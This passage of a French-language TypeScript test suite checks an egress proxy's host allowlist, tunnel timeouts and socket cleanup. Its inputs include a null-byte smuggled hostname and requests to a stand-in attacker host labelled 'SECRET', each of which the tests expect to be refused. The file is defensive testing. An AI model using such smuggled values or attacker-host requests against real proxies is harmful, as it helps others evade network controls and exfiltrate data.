    const demarre = await demarrerSortie(
      { SORTIE_HOTES: "admis.exemple.fr", SORTIE_ECOUTE: "127.0.0.1" },
      { journal: (ligne) => journal.push(ligne), port: 0 },
    );
    if (!demarre.ok) throw new Error(demarre.erreur);
    journal.length = 0;
    for (const cible of [
      "x.attaquant.test%00.admis.exemple.fr:443",
      "a..admis.exemple.fr:443",
      ".admis.exemple.fr:443",
      `${ETIQUETTE_64}:443`,
      `${NOM_254}:443`,
      "[admis.exemple.fr]:443",
      "admis.exemple.fr:0x1bb",
      "admis.exemple.fr:+443",
      "admis.exemple.fr:1e2",
      "admis.exemple.fr:0",
      "admis.exemple.fr:65536",
      "admis.exemple.fr:",
      ":443",
      "::1:443",
    ])
      expect({
        cible,
        reponse: await premiereLigne(
          demarre.port,
          `CONNECT ${cible} HTTP/1.1\r\n\r\n`,
        ),
      }).toEqual({ cible, reponse: LU_400 });
    for (const url of [
      "http://a..admis.exemple.fr/",
      "http://.admis.exemple.fr/",
      `http://${ETIQUETTE_64}/`,
      "http://x!y.admis.exemple.fr/",
      "http://admis.exemple.fr:0/",
    ])
      expect({
        url,
        reponse: await premiereLigne(
          demarre.port,
          `GET ${url} HTTP/1.1\r\nHost: x\r\n\r\n`,
        ),
      }).toEqual({ url, reponse: LU_400 });
    expect(demandes).toEqual([]);
    expect(journal).toEqual([]);
    // Le témoin : un nom admis et bien écrit, souligné compris, est résolu, puis jugé par ses adresses.
    expect(
      await premiereLigne(
        demarre.port,
        "CONNECT x_y.admis.exemple.fr:443 HTTP/1.1\r\n\r\n",
      ),
    ).toBe("HTTP/1.1 403 Forbidden");
    expect(demandes).toEqual(["x_y.admis.exemple.fr"]);
  });

  test("CONNECT SECRET.Attaquant.TEST.:443, en majuscules et au point final, est refusé sans résolution", async () => {
    const demandes = resolveurNote({});
    const journal: string[] = [];
    const demarre = await demarrerSortie(
      { SORTIE_HOTES: "admis.exemple.fr", SORTIE_ECOUTE: "127.0.0.1" },
      { journal: (ligne) => journal.push(ligne), port: 0 },
    );
    if (!demarre.ok) throw new Error(demarre.erreur);
    expect(
      await premiereLigne(
        demarre.port,
        "CONNECT SECRET.Attaquant.TEST.:443 HTTP/1.1\r\n\r\n",
      ),
    ).toBe("HTTP/1.1 403 Forbidden");
    expect(journal.at(-1)).toBe(
      "sortie : connexion refusée vers SECRET.Attaquant.TEST.:443. secret.attaquant.test:443 is not on this deployment's network allowlist. Pour l'ouvrir, l'exploitant l'ajoute à SORTIE_HOTES.",
    );
    expect(
      await premiereLigne(
        demarre.port,
        "GET http://SECRET.Attaquant.TEST./ HTTP/1.1\r\nHost: x\r\n\r\n",
      ),
    ).toBe("HTTP/1.1 403 Forbidden");
    expect(demandes).toEqual([]);
  });
});

/** Escouade (#1020) : les sockets ouverts d'un processus, celui de son écoute compris. */
function socketsDe(pid: number): number {
  if (existsSync(`/proc/${pid}/fd`))
    return readdirSync(`/proc/${pid}/fd`).filter((fd) => {
      try {
        return readlinkSync(`/proc/${pid}/fd/${fd}`).startsWith("socket:");
      } catch {
        return false; // Fermé entre-temps.
      }
    }).length;
  // macOS n'a pas `/proc`.
  const lus = Bun.spawnSync(["lsof", "-nP", "-a", "-p", String(pid), "-i"]);
  return lus.stdout.toString().trim().split("\n").slice(1).length;
}

/** Attendre que `vrai` le devienne, `borneMs` au plus ; rend le temps passé, ou null. */
async function attendre(
  vrai: () => boolean,
  borneMs: number,
): Promise<number | null> {
  const debut = performance.now();
  while (!vrai()) {
    if (performance.now() - debut > borneMs) return null;
    await Bun.sleep(20);
  }
  return performance.now() - debut;
}

/** Escouade (#1020) : les sockets que les faux sites gardent, à fermer après chaque test. */
const gardes: Socket[] = [];

/**
 * Escouade (#1020) : un faux site, ou un faux proxy amont, qui ne ferme jamais : il reçoit le FIN et
 * garde sa moitié ouverte. À chaque envoi reçu, il fait ce que dit `repondre`.
 */
async function siteQuiNeFermeJamais(
  repondre: (socket: Socket, recu: string) => void = () => undefined,
): Promise<number> {
  const server = createServer({ allowHalfOpen: true }, (socket) => {
    gardes.push(socket);
    socket.on("error", () => undefined);
    socket.on("data", (chunk) => repondre(socket, chunk.toString("latin1")));
  });
  servers.push(server as unknown as Server);
  await new Promise<void>((done) => server.listen(0, "127.0.0.1", done));
  return (server.address() as { port: number }).port;
}

/** Un client brut, qui garde sa moitié ouverte quand l'autre bout ferme. */
function clientBrut(port: number, requete: string) {
  const etat = { recu: "", fini: false };
  const socket = connect({ port, host: "127.0.0.1", allowHalfOpen: true }, () =>
    socket.write(requete),
  );
  socket.on("data", (chunk) => {
    etat.recu += chunk.toString("latin1");
  });
  socket.on("error", () => undefined);
  for (const fin of ["end", "close"])
    socket.on(fin, () => {
      etat.fini = true;
    });
  return { socket, etat };
}

const OUVERT = "HTTP/1.1 200 Connection Established\r\n\r\n";

/**
 * Escouade (#1020) : un tunnel n'avait pas d'échéance. Un site admis qui ignore la fermeture gardait
 * son descripteur dans `sortie` après le départ du client, autant de fois que le terminal d'un
 * ordinateur ouvrait un tunnel. Mesuré sur les sockets du processus.
 */
describe("aucun bout ne garde un descripteur de sortie (#1020)", () => {
  const NOMBRE = 10;
  /** Un socket que Bun ouvre pour lui-même ne compte pas : une fuite en laisse `NOMBRE` au moins. */
  const MARGE = 2;
  afterEach(() => {
    for (const socket of gardes.splice(0)) socket.destroy();
  });
  const partir: [nom: string, geste: (socket: Socket) => void][] = [
    ["remise à zéro", (socket) => socket.resetAndDestroy()],
    ["fermeture", (socket) => socket.destroy()],
    ["FIN seul", (socket) => socket.end()],
  ];

  /** Ouvrir `NOMBRE` connexions, faire partir les clients, et compter ce qu'il reste à `sortie`. */
  async function fuite(
    sortie: Awaited<ReturnType<typeof sortieEnProcessus>>,
    requete: string,
    pret: (recu: string) => boolean,
    geste: (socket: Socket) => void,
    borneMs: number,
  ) {
    const avant = socketsDe(sortie.pid);
    const clients = Array.from({ length: NOMBRE }, () =>
      clientBrut(sortie.port, requete),
    );
    const ouverts = await attendre(
      () =>
        clients.every(({ etat }) => pret(etat.recu)) &&
        socketsDe(sortie.pid) >= avant + 2 * NOMBRE - MARGE,
      5_000,
    );
    for (const { socket } of clients) geste(socket);
    const rendus = await attendre(
      () => socketsDe(sortie.pid) <= avant + MARGE,
      borneMs,
    );
    for (const { socket } of clients) socket.destroy();
    return { ouverts: ouverts !== null, rendus: rendus !== null };
  }

  test("un site qui ignore le FIN ne garde pas le tunnel : fermé aussitôt après une remise à zéro, à l'échéance de fermeture après un FIN", async () => {
    const site = await siteQuiNeFermeJamais();
    // L'inactivité est hors de portée du test : seules la fermeture et la remise à zéro agissent.
    const court = await sortieEnProcessus({
      SORTIE_HOTES: `127.0.0.1:${site}`,
      ECHEANCES_TUNNEL: "60000,500,60000",
    });
    const long = await sortieEnProcessus({
      SORTIE_HOTES: `127.0.0.1:${site}`,
      ECHEANCES_TUNNEL: "60000,60000,60000",
    });
    const requete = `CONNECT 127.0.0.1:${site} HTTP/1.1\r\n\r\n`;
    const ouvert = (recu: string) => recu === OUVERT;
    try {
      for (const [nom, geste] of partir)
        expect({
          nom,
          ...(await fuite(court, requete, ouvert, geste, 4_000)),
        }).toEqual({ nom, ouverts: true, rendus: true });
      // Une remise à zéro n'attend aucune échéance.
      expect(
        await fuite(
          long,
          requete,
          ouvert,
          (socket) => socket.resetAndDestroy(),
          4_000,
        ),
      ).toEqual({ ouverts: true, rendus: true });
    } finally {
      await court.arreter();
      await long.arreter();
    }
  }, 60_000);

  test("un tunnel où rien ne passe est fermé des deux côtés à l'échéance d'inactivité ; un octet, dans un sens ou dans l'autre, la repousse", async () => {
    // Le site bavarde seul sur `parle`, et se tait sinon.
    const site = await siteQuiNeFermeJamais((socket, recu) => {
      if (!recu.includes("parle")) return;
      const minuterie = setInterval(() => socket.write("s"), 200);
      socket.on("close", () => clearInterval(minuterie));
    });
    const sortie = await sortieEnProcessus({
      SORTIE_HOTES: `127.0.0.1:${site}`,
      ECHEANCES_TUNNEL: "1000,60000,60000",
    });
    const requete = `CONNECT 127.0.0.1:${site} HTTP/1.1\r\n\r\n`;
    const muet = clientBrut(sortie.port, requete);
    const ecoute = clientBrut(sortie.port, requete);
    const parle = clientBrut(sortie.port, requete);
    let minuterie: ReturnType<typeof setInterval> | undefined;
    try {
      await attendre(
        () => [muet, ecoute, parle].every(({ etat }) => etat.recu === OUVERT),
        5_000,
      );
      ecoute.socket.write("parle");
      minuterie = setInterval(() => parle.socket.write("c"), 200);
      expect(await attendre(() => muet.etat.fini, 4_000)).not.toBeNull();
      // Trois échéances plus tard, les deux tunnels qui servent sont toujours là.
      await Bun.sleep(3_000);
      expect({
        ecoute: ecoute.etat.fini,
        parle: parle.etat.fini,
      }).toEqual({ ecoute: false, parle: false });
    } finally {
      clearInterval(minuterie);
      for (const { socket } of [muet, ecoute, parle]) socket.destroy();
      await sortie.arreter();
    }
  }, 30_000);

  test("un client qui reste et un site qui se tait ne gardent rien au-delà de l'échéance d'inactivité", async () => {
    const site = await siteQuiNeFermeJamais();
    const sortie = await sortieEnProcessus({
      SORTIE_HOTES: `127.0.0.1:${site}`,
      ECHEANCES_TUNNEL: "1500,60000,60000",
    });
    try {
      expect(
        await fuite(
          sortie,
          `CONNECT 127.0.0.1:${site} HTTP/1.1\r\n\r\n`,
          (recu) => recu === OUVERT,
          () => undefined,
          5_000,
        ),
      ).toEqual({ ouverts: true, rendus: true });
    } finally {
      await sortie.arreter();
    }
  }, 30_000);

  test("un client qui a fini d'envoyer reçoit encore la réponse du site", async () => {
    const site = await siteQuiNeFermeJamais((socket) => {
      setTimeout(() => socket.write("un"), 300);
      setTimeout(() => socket.end("deux"), 900);
    });
    const sortie = await sortieEnProcessus({
      SORTIE_HOTES: `127.0.0.1:${site}`,
      ECHEANCES_TUNNEL: "60000,800,60000",
    });
    const { socket, etat } = clientBrut(
      sortie.port,
      `CONNECT 127.0.0.1:${site} HTTP/1.1\r\n\r\n`,
    );
    try {
      await attendre(() => etat.recu === OUVERT, 5_000);
      socket.end("question");
      expect(await attendre(() => etat.fini, 5_000)).not.toBeNull();
      expect(etat.recu).toBe(`${OUVERT}undeux`);
    } finally {
      socket.destroy();
      await sortie.arreter();
    }
  }, 30_000);

  test("un client qui a fini d'envoyer, et lent à lire, reçoit toute la réponse", async () => {
    const taille = 24 * 1024 * 1024;
    const site = await siteQuiNeFermeJamais((socket) =>
      socket.end(Buffer.alloc(taille, "x")),
    );
    const sortie = await sortieEnProcessus({
      SORTIE_HOTES: `127.0.0.1:${site}`,
      ECHEANCES_TUNNEL: "20000,300,60000",
    });
    let recus = 0;
    let ferme = false;
    const socket = connect(
      { port: sortie.port, host: "127.0.0.1", allowHalfOpen: true },
      () => socket.write(`CONNECT 127.0.0.1:${site} HTTP/1.1\r\n\r\n`),
    );
    socket.on("error", () => undefined);
    for (const fin of ["end", "close"])
      socket.on(fin, () => {
        ferme = true;
      });
    try {
      await new Promise<void>((ouvert) =>
        socket.once("data", (chunk) => {
          recus -= OUVERT.length;
          recus += chunk.length;
          ouvert();
        }),
      );
      socket.on("data", (chunk) => {
        recus += chunk.length;
      });
      socket.end("envoie");
      socket.pause();
      // Le client ne lit rien pendant plusieurs échéances de fermeture.
      await Bun.sleep(1_500);
      socket.resume();
      await attendre(() => ferme, 10_000);
      expect(recus).toBe(taille);
    } finally {
      socket.destroy();
      await sortie.arreter();
    }
  }, 30_000);

  test("un proxy de l'administration qui accepte et ne répond pas : 502 à son échéance, et rien ne reste d'un client parti", async () => {
    const amont = await siteQuiNeFermeJamais();
    const env = {
      SORTIE_HOTES: "admis.exemple.fr",
      EGRESS_PROXY_DEFAULT: `http://127.0.0.1:${amont}`,
    };
    const court = await sortieEnProcessus({
      ...env,
      ECHEANCES_TUNNEL: "60000,60000,700",
    });
    const long = await sortieEnProcessus({
      ...env,
      ECHEANCES_TUNNEL: "60000,60000,60000",
    });
    const requete = "CONNECT admis.exemple.fr:443 HTTP/1.1\r\n\r\n";
    try {
      expect(await premiereLigne(court.port, requete)).toBe(LU_502);
      for (const [nom, geste] of partir)
        expect({
          nom,
          ...(await fuite(court, requete, () => true, geste, 4_000)),
        }).toEqual({ nom, ouverts: true, rendus: true });
      // Une remise à zéro abandonne la connexion au proxy sans attendre l'échéance.
      expect(
        await fuite(
          long,
          requete,
          () => true,
          (socket) => socket.resetAndDestroy(),
          4_000,
        ),
      ).toEqual({ ouverts: true, rendus: true });
    } finally {
      await court.arreter();
      await long.arreter();
    }
  }, 60_000);

  test("en clair : une réponse finie ne laisse aucune connexion au site, que la demande ait été envoyée en entier ou non", async () => {
    // Des sites qui répondent en entier, puis gardent la connexion ouverte : un par port.
    const sites = await Promise.all(
      Array.from({ length: NOMBRE }, () =>
        siteQuiNeFermeJamais((socket) =>
          socket.write("HTTP/1.1 200 OK\r\ncontent-length: 2\r\n\r\nok"),
        ),
      ),
    );
    const sortie = await sortieEnProcessus({
      SORTIE_HOTES: sites.map((port) => `127.0.0.1:${port}`).join(" "),
    });
    const avant = socketsDe(sortie.pid);
    try {
      for (const [nom, methode, corps] of [
        ["entière", "GET", ""],
        ["interrompue", "POST", "Content-Length: 1000\r\n\r\nabc"],
      ] as const) {
        const clients = sites.map((port) =>
          clientBrut(
            sortie.port,
            `${methode} http://127.0.0.1:${port}/ HTTP/1.1\r\nHost: x\r\n${corps || "\r\n"}`,
          ),
        );
        const servis = await attendre(
          () => clients.every(({ etat }) => etat.recu.endsWith("ok")),
          5_000,
        );
        for (const { socket } of clients) socket.destroy();
        const rendus = await attendre(
          () => socketsDe(sortie.pid) <= avant + MARGE,
          4_000,
        );
        expect({
          nom,
          servis: servis !== null,
          rendus: rendus !== null,
        }).toEqual({ nom, servis: true, rendus: true });
      }
    } finally {
      await sortie.arreter();
    }
  }, 30_000);

  test("un site qui remet un tunnel ouvert à zéro n'y fait pas écrire de réponse HTTP", async () => {
    const site = await siteQuiNeFermeJamais((socket) => {
      socket.write("octets du site");
      setTimeout(() => socket.resetAndDestroy(), 100);
    });
    const sortie = await sortieEnProcessus({
      SORTIE_HOTES: `127.0.0.1:${site}`,
    });
    const { socket, etat } = clientBrut(
      sortie.port,
      `CONNECT 127.0.0.1:${site} HTTP/1.1\r\n\r\n`,
    );
    try {
      await attendre(() => etat.recu === OUVERT, 5_000);
      socket.write("bonjour");
      expect(await attendre(() => etat.fini, 5_000)).not.toBeNull();
      expect(etat.recu).toBe(`${OUVERT}octets du site`);
    } finally {
      socket.destroy();
      await sortie.arreter();
    }
  }, 30_000);

  test("un client parti pendant la résolution du nom ne laisse aucune connexion au site", async () => {
    const site = await siteQuiNeFermeJamais();
    const sortie = await sortieEnProcessus({
      SORTIE_HOTES: `127.0.0.1:${site}`,
      ECHEANCES_TUNNEL: "60000,500,60000",
      RESOLUTION_LENTE: "600,127.0.0.1",
    });
    const avant = socketsDe(sortie.pid);
    try {
      for (const [voie, requete] of [
        ["CONNECT", `CONNECT lent.exemple.fr:${site} HTTP/1.1\r\n\r\n`],
        [
          "en clair",
          `GET http://lent.exemple.fr:${site}/ HTTP/1.1\r\nHost: x\r\n\r\n`,
        ],
      ] as const)
        for (const [nom, geste] of partir) {
          const deja = sortie.resolus().length;
          const clients = Array.from({ length: NOMBRE }, () =>
            clientBrut(sortie.port, requete),
          );
          const demandes = await attendre(
            () => sortie.resolus().length >= deja + NOMBRE,
            5_000,
          );
          for (const { socket } of clients) geste(socket);
          // La résolution finit, puis l'échéance de fermeture passe.
          await Bun.sleep(1_000);
          const rendus = await attendre(
            () => socketsDe(sortie.pid) <= avant + MARGE,
            3_000,
          );
          for (const { socket } of clients) socket.destroy();
          expect({
            voie,
            nom,
            demandes: demandes !== null,
            rendus: rendus !== null,
          }).toEqual({ voie, nom, demandes: true, rendus: true });
        }
      expect(await premiereLigne(sortie.port, SANTE)).toBe("HTTP/1.1 200 OK");
    } finally {
      await sortie.arreter();
    }
  }, 60_000);

  test("en clair : un client qui part ferme la requête au site, et un site qui ferme au milieu d'un corps annoncé ferme le client", async () => {
    const muet = await siteQuiNeFermeJamais();
    const tronque = await siteQuiNeFermeJamais((socket) =>
      socket.end("HTTP/1.1 200 OK\r\ncontent-length: 100\r\n\r\nabc"),
    );
    // Coupé après ses en-têtes, avant le premier octet du corps : par un FIN, ou par une remise à zéro.
    const vide = await siteQuiNeFermeJamais((socket, recu) => {
      socket.write("HTTP/1.1 404 Not Found\r\ncontent-length: 100\r\n\r\n");
      setTimeout(
        () =>
          recu.includes(" /remise ") ? socket.resetAndDestroy() : socket.end(),
        100,
      );
    });
    const sortie = await sortieEnProcessus({
      SORTIE_HOTES: `127.0.0.1:${muet} 127.0.0.1:${tronque} 127.0.0.1:${vide}`,
    });
    const enClair = (port: number, chemin = "/") =>
      `GET http://127.0.0.1:${port}${chemin} HTTP/1.1\r\nHost: x\r\n\r\n`;
    try {
      for (const [nom, geste] of partir)
        expect({
          nom,
          ...(await fuite(sortie, enClair(muet), () => true, geste, 4_000)),
        }).toEqual({ nom, ouverts: true, rendus: true });
      const { socket, etat } = clientBrut(sortie.port, enClair(tronque));
      const coupe = await attendre(() => etat.fini, 4_000);
      socket.destroy();
      expect({
        coupe: coupe !== null,
        debut: etat.recu.split("\r\n")[0],
      }).toEqual({ coupe: true, debut: "HTTP/1.1 200 OK" });
      // Le client lit le vrai statut et la longueur annoncée : il voit que le corps manque.
      for (const chemin of ["/fin", "/remise"]) {
        const reponse = await reponseEntiere(
          sortie.port,
          enClair(vide, chemin),
        );
        expect({
          chemin,
          statut: reponse.split("\r\n")[0],
          longueur: /^content-length: 100$/im.test(reponse),
        }).toEqual({
          chemin,
          statut: "HTTP/1.1 404 Not Found",
          longueur: true,
        });
      }
      expect(await premiereLigne(sortie.port, SANTE)).toBe("HTTP/1.1 200 OK");
    } finally {
      await sortie.arreter();
    }
  }, 60_000);
});
